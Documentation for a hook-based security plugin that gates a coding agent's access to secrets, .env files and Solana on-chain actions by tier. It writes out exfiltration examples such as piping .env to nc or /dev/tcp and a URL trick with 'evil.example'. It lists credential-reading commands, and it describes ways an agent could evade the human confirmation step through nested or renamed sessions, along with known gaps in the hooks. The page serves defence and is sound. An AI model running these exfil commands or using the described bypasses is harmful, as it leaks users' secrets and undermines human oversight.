# Firewall tiers

safe-ai-skill takes a **tier** as an input and varies its gates with it. The tier is a posture, not a sandbox: the plugin is hook-level string analysis, and [what it cannot protect on its own](../README.md#security-model-and-limitations) applies at every tier. This page describes the 1.3.2 behaviour; the [CHANGELOG](../CHANGELOG.md) lists what changed in each release.

## Who owns what

solana-ai-kit ([ai-kit#264](https://github.com/solanabr/ai-kit/issues/264)) and this plugin split the firewall by what each can structurally enforce.

| Owner | Owns |
|---|---|
| solana-ai-kit | The OS sandbox (filesystem denies, `deniedDomains` at the syscall), permission rules, tier selection and regeneration (`/firewall`, `.claude/security.json`), and its own hooks for git, publish, fetch-and-execute and `gh`. This plugin now carries hook-level counterparts for the git and `gh`, fetch-and-execute and MCP tool-name rules (below), kept as defence in depth; the publish gate is not covered here |
| safe-ai-skill | Solana-semantic gates (cluster, amounts, irreversible and authority actions, mainnet, grants); secrets for plugin-only users (key material and home stores hard-denied; project `.env` reads and writes by tier, as the kit does; the `env` CLI, varlock and redaction); supply chain (scan, pins, Skill/slash deny, no moves); the tier as an **input**; a best-effort exfil tripwire ([#19](https://github.com/solanabr/safe-ai-skill/issues/19)) and the git and `gh`, tamper, download-and-run, env-dump, encoded-command and MCP tool-name gates (see [Tripwire gates by tier](#tripwire-gates-by-tier)); a settings manager that writes the sandbox and permission block ([`firewall`](#settings-manager)) |
| Shared | Versioned list files in `policy/shared/` (`credentials.list`, `exfil-hosts.list`, `onchain-verbs.list`) and a conformance corpus. Only this plugin reads them today: the kit keeps its own copies and has no corpus runner. The two layers' headless rules differ (see [Headless](#headless)) |

Defence in depth is kept only where the mechanisms differ (a hook against a syscall, a Rust parser against an awk one). The plugin does not reimplement sandbox semantics and does not promise what only a sandbox can do.

## Names, order, and Off

`off < relaxed < medium < high`. The default is `relaxed`. The old names are input aliases through 1.x: `strict` is `relaxed`, `paranoid` is `high`, `autopilot` is `relaxed` (see [Migration from profiles](#migration-from-profiles)).

**Off is not `SAFE_AI_SKILL_DISABLE=1`.** At Off every row of the [table below](#behaviour-per-gate) that denies at Off still denies: key material and credential stores, shell and REPL history, key material or an env file sent to the network, raw reads of env files other than the project's `.env`/`.env.*`, irreversible on-chain actions on mainnet or an unidentified cluster, default-wallet destruction, the tamper tripwire, the prompt guard and redaction. In a release build Off differs from Relaxed in three rows: the supply-chain deny for combination, drift, `lock_mismatch` and unscanned packs (reported instead); the exfil host list, which is empty at Off (a request to a listed host has no opinion there, and `secrets.exfil_hosts_extra` is ignored); and the raw-read deny of production env files (`.env.production`, `.env.prod*`). The other exfil checks (secret-shaped data, encoded blobs) and the tamper, env-dump and encoded-command gates apply at Off. `SAFE_AI_SKILL_DISABLE=1` stays the only switch that turns the hooks off, and the shim ignores it in strict mode and when the project's committed `.claude/settings.json` mentions it.

No tier, grant, repo setting or env variable relaxes a `deny` row.

### How the tier is chosen

Per hook call, with the project root as the canonical git toplevel of the payload's `cwd`:

1. **Base:** `relaxed`.
2. **User scope:** the authenticated `tier.json` in the plugin's trusted data directory: `projects[<root>]` if present, else `global`, else base. This is the **only** channel that can select a tier below base.
3. **Raise-only hints,** `effective = max(user, hints…)`. Each hint that is lower than the current value is ignored, with a note in the SessionStart summary:
   - solana-ai-kit's `.claude/security.json`: the highest of top-level `tier`, `declared.tier` and `enforced.tier` (a regular file up to 256 KiB; a malformed one is ignored with a note). The plugin never reads it as a lowering.
   - a repo's `.safe-ai-skill/policy.yaml` `tier` (or the legacy `active_profile`);
   - the env variable `SAFE_AI_SKILL_TIER` (alias `SAFE_AI_SKILL_PROFILE`). A repo's `.claude/settings.json` `env` block can set it, which is why it can only raise.
4. **Floors always apply.** To get less than a repo's or the kit's floor, change the floor (for example through the kit's `/firewall`), not the plugin.

A `tier.json` in the trusted data directory that fails authentication (forged or hand-edited so its MAC fails, an older copy put back, or its state `key` removed) or that was deleted while the authenticated generation index shows a tier was stored makes the tier **High** until you run `safe-ai-skill tier …` again. SessionStart, `status` and `tier` print a note naming the cause (`tier_state` is `failed authentication` or `deleted`). Lowering from there needs the usual confirmation; `safe-ai-skill tier high` replaces the file at once. A `tier.json` in an untrusted data directory is still only ignored, with a note, and the default applies (the untrusted location is the problem, not the file). The tamper gate denies agent writes to the data dir either way.

`safe-ai-skill tier` and `safe-ai-skill status` print `tier: <t> (<source>); sandbox: <state>; lists: contract <version> <sha>` and each ignored hint. SessionStart prints the same line when the tier isn't the plain default, a hint was ignored, or there is anything else to report (a loosening, a migration notice, a pack finding); a clean session at the default tier prints nothing. When the sandbox isn't `On` the label reads `relaxed (hooks only)`.

### Changing the tier: `safe-ai-skill tier`

```bash
safe-ai-skill tier                      # show tier, source, sandbox state, ignored hints
safe-ai-skill tier <name> [--project]   # off | relaxed | medium | high
safe-ai-skill tier --env-read deny|tier [--project]
safe-ai-skill tier --clear [--project]
```

- **Raising** the tier, or tightening `--env-read` to `deny`, applies at once.
- **`--env-read ask` was removed in 1.2.0** and is refused; a stored `ask` is rewritten as `tier` at the next SessionStart, with a one-time notice (see [Project `.env` files](#project-env-files)).
- **Lowering** the user value, or loosening `--env-read` back to `tier`, creates a pending request. Claude Code shows **you** an 8-digit code in a hook message (right after the command, or at your next prompt or session start), never in the agent's context. The request takes effect when your next prompt is exactly `safe-ai-skill confirm <code>`, on its own line, within 10 minutes, once. The payload is re-validated and the change audited. A confirm line inside pasted text is refused; three wrong codes cancel every pending request.
- The agent may run `safe-ai-skill tier` (it can only raise, or create a request it cannot confirm). The tamper tripwire keeps denying a Bash-invoked `confirm` and the hook subcommands.
- **Session binding.** A request belongs to one Claude Code session (`session_id`): the session whose Bash tool ran the command (`CLAUDE_CODE_SESSION_ID`), or, for a request made in a terminal, the first interactive session that shows its code. The code is shown and accepted only there. Resuming keeps the id; `--fork-session` and `/clear` make a new one. Another session's attempts are refused without counting toward the lockout, and a lockout cancels only the session's own requests.
- **Interactive sessions only.** Nothing is announced or confirmed in a headless session (the signals below), in a non-interactive `claude -p`, or in a Claude Code session started from inside another Claude Code CLI, found by walking the hook's process ancestry (`/proc`, or `ps` with a 3 s limit) to the Claude Code CLI that ran it. When the ancestry cannot be determined (no process table, as on native Windows; `ps` denied as in a sandbox, or slower than 3 s; a missing parent; a chain over 64 deep), nothing is announced or confirmed either: the session id cannot vouch on its own, because the agent can steer it (`CLAUDE_CODE_SESSION_ID`, `--session-id`, `--resume`, `-c`). A Claude Code process anywhere above the hook's Claude Code CLI (an agent's nested `claude`, interactive or `-p`, including `--resume <your id>`, `-c` and `--session-id` runs) is refused. A code typed in a refused session is refused without consuming the request or counting a wrong code, and only you are told why. The Claude Desktop app (`…/Claude.app/Contents/MacOS/Claude`) and IDE hosts are not Claude Code CLIs, so a session they host is not "nested"; a host that runs Claude Code with `-p`/`--print` cannot confirm. Whether the Desktop app or IDE integrations run Claude Code in print mode is **unverified**.
- **Where confirmation works:**

  | Request made… | Interactive Claude Code session you started (ancestry readable) | Ancestry undeterminable (native Windows, sandboxed hook, `ps` denied or slow) | `claude -p`, nested, headless/CI |
  |---|---|---|---|
  | by the session's agent (its Bash tool) | yes, in that session | no | no |
  | from a terminal outside any session | yes, in the first such session to show the code | no | no |

  A code never works in another session. **Native Windows:** confirmations (lowering the tier, loosening `env_read`, grants, `verify trust`/`approve`) are unavailable, because the engine cannot read the process table there; raising the tier and everything else work. Use WSL for those actions.
- **Residuals.** Processes are recognised by their argument words, which a nested session's launcher chooses (`exec -a bash claude -p …` looks like a shell), and a nested run started with the owner's session id (`claude --resume <id> -p`, `--session-id <id>`, `-c`) passes the session binding. Both are what the Bash gates' ask is for: `gate-bash` and `gate-bash-secrets` ask about (deny at High or headless) any nested `claude` they can see with `-p`/`--print`, `-c`/`--continue`, `-r`/`--resume`, `--session-id`, or a prompt piped or redirected into it, also behind wrappers (`exec -a NAME`, `env -u VAR`, `timeout 5`, `xargs`, `npx`) or `$(which claude)`. A renamed or linked `claude` binary, or one reached through an expansion, is not seen.
- `mode` is a deprecated alias for `tier`.
- solana-ai-kit's `/firewall` reaches this only by running `safe-ai-skill tier <t> --project` (a proposed kit change); there is no other handoff file. Until the kit change lands, `/firewall` does not run it; run `safe-ai-skill tier <t> --project` yourself.

### Sandbox detection

`sandbox::state(root)` reports `On`, `Off` or `Unknown` from the first `sandbox.enabled` found in Claude Code's settings precedence: managed, project local, project, then the user settings under `$CLAUDE_CONFIG_DIR` or the passwd home (never the `HOME` environment variable, which a repo can set). `On` also needs a supported platform: macOS, or Linux with `bwrap` at a fixed system path; never native Windows.

This is **declared configuration, not a runtime proof.** The plugin cannot see that a given process is actually sandboxed, and commands the kit lists in `excludedCommands` run unsandboxed whatever the setting says. It changes the tier label and the `denyRead` snippet `safe-ai-skill doctor` prints, and nothing else: project `.env` reads follow the tier whatever the state (1.1.0's sandbox-conditioned opt-in is gone).

## Behaviour per gate

The table below is the behaviour of each gate at each tier. It is the table the code is checked against (`GATE_TABLE` in `tier.rs`); the sections that follow explain it. `n/o` is no opinion: empty stdout, and the call continues into Claude Code's own permission flow. `deny` rows are never relaxed by a grant, tier, repo setting or env variable. At High the engine never emits `allow`, and no tier emits `defer`.

| Gate | Off | Relaxed | Medium | High |
|---|---|---|---|---|
| Credential stores and key files, read by path or by command | deny | deny | deny | deny |
| Shell and REPL history files, read by path or by command ([below](#shell-and-repl-history)) | deny | deny | deny | deny |
| Key material sent to a network command | deny | deny | deny | deny |
| Project `.env` / `.env.*`, raw read (Read, Grep, Bash readers, MCP executor code) | n/o | n/o | n/o | deny |
| … with your user-scope `env_read: deny` (or a repo's) | deny | deny | deny | deny |
| Other env files, raw read (`.envrc`, `*.env`, `.dev.vars`, `~/.config/solana/cli/config.yml`, env files outside the project) | deny | deny | deny | deny |
| varlock commands that print values | = raw read | = raw read | = raw read | = raw read |
| `.env.schema` and templates (content guard applies) | n/o | n/o | n/o | n/o |
| Write/Edit/MultiEdit, Bash write (`>`, `sed -i`, `mv`, …) or agent `env set\|unset` to a project `.env` / `.env.*` | n/o | n/o | deny | n/o |
| … to another env file | n/o | n/o | deny | deny |
| `env keys` | n/o | n/o | n/o | n/o |
| Pattern redaction (keys, seeds, PEM, vendor tokens) in successful tool results | on | on | on | on |
| Value scrub of project env values in successful tool results, except the Read response of a raw read the tier permits | on | on | on | on |
| Irreversible on-chain action (`--final`, `program close` (program or buffer), `spl-token close-mint`/`close`/`burn`, `authorize --disable`, …) on mainnet or an unknown cluster | deny | deny | deny | deny |
| … on a positively identified localnet, devnet or testnet (never relaxed by a grant) | ask | ask | ask | ask |
| Default-wallet destruction (keygen `--force`, file overwrite/delete) | deny | deny | deny | deny |
| Value-moving or authority-changing action on mainnet or an unknown cluster | ask | ask | ask | deny |
| … with a live confirmed grant covering it (grantable scopes only) | allow | allow | allow | deny |
| … on an identified test cluster: deploy/upgrade | n/o | n/o | n/o | n/o |
| … transfer within spend caps | allow | allow | allow | n/o |
| … authority change | ask | ask | ask | ask |
| Solana command the parser cannot read (opaque or dynamic) | ask | ask | ask | deny |
| Shell code a command substitution prints that the parser cannot resolve, run through a pipe, a here-string or a process substitution (#50) | ask | ask | ask | deny |
| MCP value-moving or signing tool (`gate-mcp`) | ask | ask | ask | deny |
| Env data flowing into a network sink (`cat .env \| nc h 9`, `curl -H "$(cat .env)" …`, `scp .env`, `curl -d @.env`, `dotenv -e .env -- curl …`; not to localhost) | deny | deny | deny | deny |
| Inline `curl`/`wget` POST body (no file upload) to a known Solana RPC host | n/o | n/o | n/o | ask |
| Inline `curl`/`wget` POST body to any other non-localhost host, or a file-body upload (`-d @file`, `-T`, `-F k=@file`) | ask | ask | ask | ask |
| Supply chain: combination rule, drift, lock mismatch, unscanned pack | report | deny in place | deny in place | deny in place |
| Supply chain: HIGH heuristic (unreviewed pack) | report | report | report | deny in place |
| Tamper tripwire, authenticated state, prompt guard | on | on | on | on |

**Note: production env files.** A raw read of `.env.production`, `.env.prod` or `.env.prod*` (not a template or schema) is not a row of this table: it has no opinion at Off and is denied from Relaxed up, so it is the one exception to the "Project `.env` / `.env.*`, raw read" row at Relaxed and Medium. It keys on the name as given, so a glob, a differently named symlink or a directory Grep gets past it.

What each row covers is explained in the sections below. At High the engine never emits `allow` (a grant or a within-cap transfer falls back to Claude Code's own flow), no tier emits `defer`, and headless runs turn every `ask` into a `deny`. A command line chaining two or more gated on-chain actions, or holding any hard-guard ask, is never covered by a grant, and a Bash command over 256 KiB (or with more than 2048 nested expansions) asks without being parsed (deny at High and headless). The project `.env` rows follow solana-ai-kit's tiers: open below High, written only below Medium (High leaves writes open, as the kit does, since the model can no longer read the file back). The exfil, tamper-content, git and `gh`, container, key-file, permission-request, download-and-run, env-dump, encoded-command and MCP tool-name gates are not rows of this table; their verdicts per tier are in [Tripwire gates by tier](#tripwire-gates-by-tier).

### Project `.env` files

A **project env file** is `.env` or `.env.*` (not a template, `.env.schema` or dotenvx key file) inside the session's project, judged by its resolved name and path: `.env.shared` linked to a file outside the project, `.env.w` linked to `tls.pem`, or `../other/.env`, is not one. The session's project is the git toplevel of `CLAUDE_PROJECT_DIR` (else of the hook cwd), or that directory itself without a git repository; it is fixed for the session, so a `cd` never makes another project (`cd ../repo2; cat .env` denies at every tier, `cd apps && cat ../.env` is a project read); a nested git repository below it is another project; and a root at `/`, a home directory or above one has no project env files (the 1.1.0 deny). **Key material is never a project env file:** dotenvx private keys (`.env.keys`, `.env.keys.*`, `.env.*.keys`, also in `credentials.list`) and any project env file whose content holds a keypair, a private-key block or a `DOTENV_PRIVATE_KEY` value (scanned up to 1 MiB) are denied, read and write, at every tier, in Read, Grep, Bash and MCP code. The model is solana-ai-kit's:

| | Off | Relaxed | Medium | High |
|---|---|---|---|---|
| Raw read of a project env file | n/o | n/o | n/o | deny |
| … a production env file (`.env.production`, `.env.prod`, `.env.prod*`; not a template or schema) | n/o | deny | deny | deny |
| … with your `env_read: deny` (or a repo's) | deny | deny | deny | deny |
| Raw read of another env file (`*.env`, `.envrc`, `.dev.vars`, `.varlock-frozen-env`, `~/.config/solana/cli/config.yml`, env files outside the project) | deny | deny | deny | deny |
| Env data flowing into a network sink | deny | deny | deny | deny |
| Write to a project env file | n/o | n/o | deny | n/o |
| Write to another env file | n/o | n/o | deny | deny |

**At Off, Relaxed and Medium the model sees the values.** The guarantee there is that a secret won't *additionally* reach a third party, not that the model never sees it; a value it has seen can leave through channels a hook can't fully gate (a `WebFetch` URL or MCP argument to a host that is not on the exfil list, MCP server processes, DNS). The sandbox's `deniedDomains` is the control ([SECURITY.md](../SECURITY.md#project-env-at-off-relaxed-and-medium)). Medium denies writes rather than asking, because an ask is walked around by `python3 -c`, `perl -pi` or `sed -i`; High leaves writes open, as the kit does, since the model can no longer read the file back (Claude Code's Edit tool also needs a prior Read).

- **Raw reads** are a Read, a Grep with a file path (or a directory Grep inside the project whose glob names `.env`, which then keeps excluding every other env file), an MCP path argument, and any Bash command naming the file, whatever the program (`cat`, `paste`, `tar`, `vim`, `find … -exec`, `git show REV:.env`), also behind wrappers such as `timeout 5` or shell keywords, inside `sh -c '…'`, as a path anywhere in interpreter code (`python3 -c "open('.env')"`, `node -e`, `ruby -e`, `perl -e`, behind `uv run`/`npx`, code on stdin; escapes and adjacent literals decoded), through `xargs -a .env` or `echo .env | xargs cat`, as an input redirect (`tr ';' x < .env`), and `source .env`. A wildcard (`cat .e*`) is not resolved to one file and denies at every tier. A mention of an env file in interpreter code counts as a read even when the code only prints or lists the name (`python3 -c "print('.env')"`): the scan can't tell a mention from a read; an awk or Perl match pattern (`~ ".env"`, `/\.env/`) and a bare dotted identifier (`process.env`) are not paths. Interpreter code with more distinct paths than the gate inspects asks. Metadata commands (`ls`, `stat`, …), a search's pattern (`grep -q .env .gitignore`), `find` without `-exec` and `safe-ai-skill env` are not reads. Only these loaders may name an env file without it counting as a read: `node|bun --env-file F <script>` and `deno run --env-file F <script>` with a file-path script (not `-`, `data:` or `http(s):`), no inline-code or print flag and no piped or redirected input on the line; `docker run|create --env-file F <image>` with nothing after the image and no `--entrypoint`; `docker compose|docker-compose --env-file F` with `up`, `start`, `restart`, `build`, `pull`, `down`, `stop`, `ps` or `logs`; and `dotenv -e F -- <cmd>` / `dotenvx run -f F|--env-file=F -- <cmd>` when `<cmd>` is one of those or a build tool (`npm start|test|run <name>`, `pnpm`, `yarn`, `next`, `vite`, `anchor`, `cargo`, `make`; never `exec`, `dlx`, `node`, `env` or `run env`, and no printer or inline code in its words). A `--import`, `--loader`, `--require` or `-r` value that is a `data:` or `http(s):` module counts as inline code. Every deny names `safe-ai-skill env keys|set|unset` and, when the project has a `.env.schema` or varlock, `varlock load --agent` and `varlock run -- <cmd>`.
- **To the network:** env data that can flow into a network sink is denied at every tier; a read and an unrelated network command on one line are not (`cat .env && curl localhost:3000/health`, `cat .env; gh pr view 3`). The line is split into statements and pipeline stages (outside quotes, substitutions and here-documents), and a flow is: a read upstream of, or in the same stage as, a sink (a pipe, an input redirect, a here-string, a process or command substitution in its words: `cat .env | curl -d @- …`, `nc h 9 < .env`, `curl -H "$(cat .env)" …`, `cat .env > /dev/tcp/…`); an env file loaded into the shell (`source`, `.`, `export $(…)`, `env $(…)`, `X=$(cat .env)`) followed by a sink with an expansion in its words or by network code; a reader's output file later sent by a sink (`cat .env > /tmp/x; curl -T /tmp/x …`); a command naming an env file whose following words run a sink or network code or load a remote script (`dotenv -e .env -- curl …`, `dotenvx run -f .env -- sh -c '…'`, `deno run --env-file=.env https://…`); and interpreter code that names an env file and opens a network client (`requests.`, `urllib`, `fetch(`, `socket`, …; the code strings only, a URL alone is not one). A sink is `curl`, `wget`, `nc`/`ncat`/`netcat`, `socat`, `telnet`, `ssh`, `scp`, `sftp`, `rsync` with a remote, `ftp`, `httpie`/`xh`, `aria2c`, `aws`, `gsutil`, `gcloud`, `az`, `rclone`, `s3cmd`, `sendmail`/`mail`, `websocat`, `grpcurl`, `openssl s_client|s_server`, `gh api|gist|secret set|release upload|--body-file`, `dig`/`host`/`nslookup` with an expansion, also as a `busybox`/`toybox` applet, unless all its destinations are this machine (`localhost`, `127.0.0.1`, `::1`). So is a secret file uploaded by path (`curl -d @.env`, `-T`, `-F k=@`, `wget --post-file`). This is a tripwire over command text, not the control.
- **Writes** are Write, Edit, MultiEdit and NotebookEdit; an agent-run `env set|unset`; and the Bash forms the hooks recognise: an output redirect (`>`, `>>`), `tee`, `truncate`, `dd of=`, `rm`/`unlink`/`shred`, the destination of `cp`/`mv`/`ln`/`rsync`/`install` (`cp .env.example .env`), the source of `mv` (a read too), an in-place edit (`sed -i`, `perl -pi`, `ruby -i`), and interpreter code that names the file and holds a write call (`write`, `append`, an `'a'`/`'w'` mode, `unlink`, `rename`, `set_key`, …; a read too). As the source of `cp`, `ln` or `rsync`, or in `tar`/`zip`, the file is a read. A redaction marker written into any env file is denied at every tier. A write the parser can't see is the sandbox's (`denyWrite`).
- **`env_read`.** `tier` (the default) follows the table; `deny` denies project env reads at every tier. Only you set it (`safe-ai-skill tier --env-read deny|tier`; tightening applies at once, loosening needs your confirmation). A repo's `secrets.env_read: deny` tightens it for that project; any other repo word is ignored, and the plugin's default policy may say only `tier` or `deny`. 1.1.0's `ask` and its sandbox condition were retired in 1.2.0.
- **varlock value printers** (`varlock printenv`, `reveal`, `load --format json|env|shell` without `--agent`) follow the raw-read row.
- **`.env.schema` and templates** (`.env.example|.sample|.template|.dist`) are readable, subject to the content guard: a schema holding key material, a literal credential, over 64 KiB or not a regular file is denied.
- **`env keys`** is always open.
- **Redaction** of key, seed, PEM and vendor-token patterns, and the **value scrub** (literal values from the project's env files replaced with `«redacted:KEY»`), run at every tier on **successful** tool results. The one exception is the Read tool's response to a raw read the tier permits (Off, Relaxed and Medium): pattern redaction still applies, but the values stay, so a read-then-Edit round trip can't write `«redacted:KEY»` over a real value. Bash output (`cat .env`) is always value-scrubbed. A failed tool call (a Bash command that exits non-zero, a Read, Grep or MCP error) is not redacted: Claude Code fires `PostToolUseFailure` for it, which can add context but cannot replace the output, so the raw text reaches the model. The `failure-notice` hook then tells the model not to repeat or send it and warns you (key names only, never a value). See [Known holes](#known-holes).

## On-chain: unrecoverable vs counterparty

The axis is whether an action destroys a capability **even for its rightful owner** (Class U) or moves value or capability to a counterparty (Class C). Only Class U can be judged without knowing the counterparty. Class C is controlled by spend caps, grants and unrelaxable hard-guard asks, and denied at High.

### Class U: unrecoverable actions

Defined by the `irreversible` rows of `onchain-verbs.list`:

- `--final` on `program deploy|write-buffer|upgrade|set-upgrade-authority` (`solana`, `anchor program`, `anchor deploy -- --final`), any `program-v4` subcommand with `--final`, `program-v4 finalize`;
- `program close` in every form: a program (`--bypass-warning`) or a buffer (`<buffer>`, `--buffers`). The command line cannot tell a program from a buffer, so every close is Class U and no grant covers it;
- `spl-token authorize … --disable` (any authority), `spl-token close-mint`, `close`, `burn`; `anchor idl erase-authority`, `anchor idl close`; `close-vote-account`.

The verdict is keyed on the resolved cluster (flag, then a `-C` config file, then for `anchor` the nearest `Anchor.toml`, then the CLI config as `solana config get` reports it; `ANCHOR_PROVIDER_URL` can only make an anchor command riskier, and a command line that sets a variable the CLIs read their config through, or changes directory or the CLI config first, makes later commands Unknown). **Mainnet, Unknown, or any cluster not positively identified as localnet, devnet or testnet is a deny**, with the exact command echoed ("run it yourself"). **A positively identified localnet, devnet or testnet is a hard-guard ask.** Only exact hosts with an `http(s)://` or `ws(s)://` scheme count (`devnet.attacker.example` and a schemeless `devnet.helius-rpc.com` are Unknown). No grant, tier, repo setting or env variable relaxes either verdict, and Class U is not grantable.

**Wallet destruction (cluster-independent, deny at every tier):** `solana-keygen new|recover` with `--force`/`-f` and no `-o`, or an output resolving to `~/.config/solana/id.json` or the CLI config's `keypair_path`; Write, Edit and NotebookEdit to that file; Bash `rm`, `mv`, `cp`, `tee`, `dd of=` or `>` targeting it.

### Class C: value or capability to a counterparty

Transfers (`solana`, `spl-token`), deploy, upgrade, write-buffer, extend, `set-upgrade-authority` and `spl-token authorize` to a new key, `anchor idl set-authority`, stake/vote/nonce withdraws, `spl-token gc`.

- On mainnet or an Unknown cluster: ask at Off, Relaxed and Medium; deny at High. A confirmed grant that covers it (grantable scopes only, a mainnet deploy included) allows below High and never at High. Policy `network.mainnet: deny` forces a deny at every tier.
- A grant covers one action of its scope. A command line joining two or more gated on-chain actions, or holding any hard-guard ask, is never covered by a grant and asks (deny at High). A grant allows only a direct `solana …`/`spl-token …`/`anchor …` command; the same command behind a wrapper (`env FOO=1 …`) gets no allow from the plugin.
- On an identified test cluster: deploy and upgrade have no opinion; a transfer within the spend caps is allowed below High (no opinion at High); an authority change asks at every tier.
- The hard guards `set_authority` and `account_close` stay unrelaxable. A program buffer close is Class U (see above), never grantable.

### Authority verbs, token amounts and cluster parsing

- **Authority verbs.** These hand an account's authority to another key and are hard-guard authority changes (ask at every tier, no grant covers them, deny at High on mainnet or an unidentified cluster): `solana stake-authorize`, `vote-authorize-voter`, `vote-authorize-withdrawer` (each also as `-checked`), `authorize-nonce-account`, `stake-set-lockup` and `stake-set-lockup-checked`, `vote-update-validator`; `create-stake-account`, `create-stake-account-checked` and `create-nonce-account` when given `--stake-authority`, `--withdraw-authority`, `--custodian` or `--nonce-authority`; and `spl-token approve` and `authorize` (`spl-token authorize --disable` is Class U above).
- **`solana feature`.** Only `feature status` is read-only; `feature activate` and `revoke` send a transaction and ask. The lookups `stake-account`, `vote-account` and `nonce-account` are read-only (no opinion).
- **Token amounts are token units.** An `spl-token transfer` amount, and an MCP token transfer, never reach the SOL per-tx or daily caps or the spend ledger, and no SOL grant covers them (hard guard). On a positively identified devnet, testnet or localnet there is no opinion; on mainnet or an unidentified cluster it asks, which is a deny headless, and also at High.
- **RPC URLs.** Only `http(s)://` and `ws(s)://` URLs with an exact known host identify a cluster. The authority ends at the first `/`, `\`, `?` or `#`, so `https://evil.example\@api.devnet.solana.com` is the host `evil.example`; a URL whose authority holds anything but letters, digits, `.`, `-`, `:`, `@` and brackets identifies nothing (Unknown). An unquoted glob character (`?`, `*`, `[`) in the path or query of a `--url` value whose scheme and host hold none leaves the cluster as spelled, so `--url https://api.mainnet-beta.solana.com/?x` is judged like the quoted form (a 20 SOL transfer there still hits the hard per-tx cap).
- **`-C`/`--config <file>`.** The file's cluster is trusted only when it parses as one YAML mapping with a string `json_rpc_url`, exactly one unindented `json_rpc_url:` line, and the same value on that line and in the parse (no duplicate, flow, anchor, alias or second document). Anything else, an unreadable file or a path spelled with an expansion or glob is Unknown.

A Solana command the parser can't read (a name inside `bash -c "solana $X"`, `eval`, a pipe into `sh`, a program spelled as an expansion) asks as a hard guard, and denies at High. A Bash command over 256 KiB, or with more than 2048 nested expansions, asks without being parsed (deny at High and headless). An MCP tool that moves value or signs asks, and denies at High (an MCP call names no cluster).

`gate-bash` runs for every Bash call (one unconditional `hooks.json` entry with `onFailure: block`), so wrapped, quoted and path-qualified forms and `solana-keygen` all reach it; a fast path answers no opinion for commands that cannot concern it. If the engine crashes, Bash calls are blocked until it is fixed.

### Escapes

Only from user scope, by a confirmed grant where one applies. Repo or env escapes (`CONFIRM_MAINNET`-style) are ignored. Class U has no escape.

## Key material and home credential stores

One shared list, `credentials.list`, with the classes `key_material`, `host_token`, `vault`, `browser_store` and `wallet_ext` (cloud and infrastructure CLI tokens, `~/.config/gcloud`, `~/.azure`, `~/.config/doctl`, `~/.terraform.d/credentials.tfrc.json`, `~/.config/helm` and `~/.vault-token`, are `host_token`). All of them hard-deny at **every tier**: this is deliberately not the kit's split that leaves host tokens readable below Medium, because a hook only sees agent reads, so subprocess `npm` and `gh` keep working.

- **Surfaces:** Read, file Grep, directory Grep, MCP path arguments, and any Bash command naming a store (metadata-only commands such as `ls`, `stat` and `test` excepted; a `NAME=<store path>` assignment counts). Glob lists names only and stays ungated.
- **SSH identities:** `ssh`, `scp` and `sftp` may name a key under `~/.ssh` as their identity (`-i <key>`, `-o IdentityFile=<key>`), and `ssh-keygen -y -f <key>` may print its public key: the key is used, not printed. Any other use of a private key path (`scp ~/.ssh/id_rsa host:`, `cat`, `ssh-add`) is denied. Solana signers may name a keypair under `~/.config/solana` or a `*-keypair.json`; the on-chain gates own those commands.
- **Directory Grep:** exclusion globs for every credential class are appended to its `glob`. A Grep rooted at or above `$HOME` gets all of them (this closes the 1.0.1 leak where a directory-wide Grep could return `.env*` contents). This also hides `.env.example` and `.env.schema` from directory searches; read them directly. A Grep rooted inside a credential store is denied.
- **Moved and linked stores.** A store that an environment variable relocates is protected at its new place: `GH_CONFIG_DIR`, `DOCKER_CONFIG`, `CARGO_HOME`, `AWS_SHARED_CREDENTIALS_FILE`, `AWS_CONFIG_FILE`, `KUBECONFIG`, `NPM_CONFIG_USERCONFIG`, `NETRC`, `GNUPGHOME`, `PASSWORD_STORE_DIR`, `CLOUDSDK_CONFIG`, `AZURE_CONFIG_DIR`, and `XDG_CONFIG_HOME` for every `~/.config/…` store. The hook reads these from its own environment, not from an assignment typed in the command. A single-file store is also recognised through a hard link (same device and inode), whatever the link is called or where it sits. The macOS Bitwarden desktop data directory is a store too.
- **MCP path arguments.** A `path` argument of an MCP tool that would let a recursive reader (context-mode's indexer, a filesystem server's search) reach a store is denied: the path is at or above a store, or an immediate child is a symlink into one. A link nested deeper is a residual.
- **Command-form readers** (plugin-internal, not path globs): `gcloud auth print-access-token` and `print-identity-token` (also under `application-default`), `gcloud config config-helper`, `az account get-access-token`, `gh auth token`, `git credential fill`, `security find-generic-password -w` and `find-internet-password -w`, `aws configure get *secret*` and `export-credentials`, `npm config get *_authToken`, `docker-credential-* get`, `secret-tool lookup`, `pass show`, `op read`, `bw get`.
- **`~/.ssh/**`:** `config`, `known_hosts` and `*.pub` are readable; private keys and `authorized_keys` stay denied. Writes there are a gate of their own ([Writes to `~/.ssh`](#writes-to-ssh)).
- **Transcripts:** `~/.claude/projects/**` (and `$CLAUDE_CONFIG_DIR/projects`) and the plugin's state key are read-denied, through Read, Grep and Bash. A custom `$CLAUDE_CONFIG_DIR` (as the hook process has it) is protected like `~/.claude`: a Grep rooted in its `projects/` denies, a Grep over it or above it excludes its transcripts and credentials file, and a Bash word spelling `$CLAUDE_CONFIG_DIR` or `${CLAUDE_CONFIG_DIR}` is expanded before it is judged. **This also stops the agent reading its own auto-memory files** (`~/.claude/projects/<project>/memory/…`) with its tools. That is deliberate: the deny covers the whole `~/.claude/projects/**` tree, which also holds the transcripts that record hook messages, and there is no carve-out for the memory subdirectory. Open those files yourself.
- `~` means the passwd home and `$HOME` (`%USERPROFILE%` on Windows), and matching is case-insensitive on macOS and Windows, on both the path as typed and the symlink-resolved path.
- **Residual** (printed by `doctor`): subprocess, compiled or encoded reads. Only the sandbox closes them.

## Tripwire gates by tier

Gates that judge command text, tool arguments or file content rather than a path or a cluster. They are not rows of the [table above](#behaviour-per-gate); this is their per-tier behaviour. `ask` is a deny when headless. A tier raises an `ask` to a deny only where the cell says so.

| Gate | Off | Relaxed | Medium | High |
|---|---|---|---|---|
| Exfil: request to a host on the tier's exfil list (a send, or a host that is not a paste or file-drop host) | n/o | deny | deny | deny |
| Exfil: GET from a paste or file-drop host | n/o | ask | ask | ask |
| Exfil: secret-shaped data in the URL or body to a host that is not a developer service | deny | deny | deny | deny |
| Exfil: base64 or hex blob of 64+ characters to such a host | ask | ask | ask | ask |
| Exfil: `git push` to a URL or a remote added or re-pointed on the same line, host not a developer service | ask | ask | ask | ask |
| Exfil: browser script that reads cookies or storage and calls a network sink | ask | ask | ask | ask |
| Tamper: a write that turns protection off (settings, agent definition) | deny | deny | deny | deny |
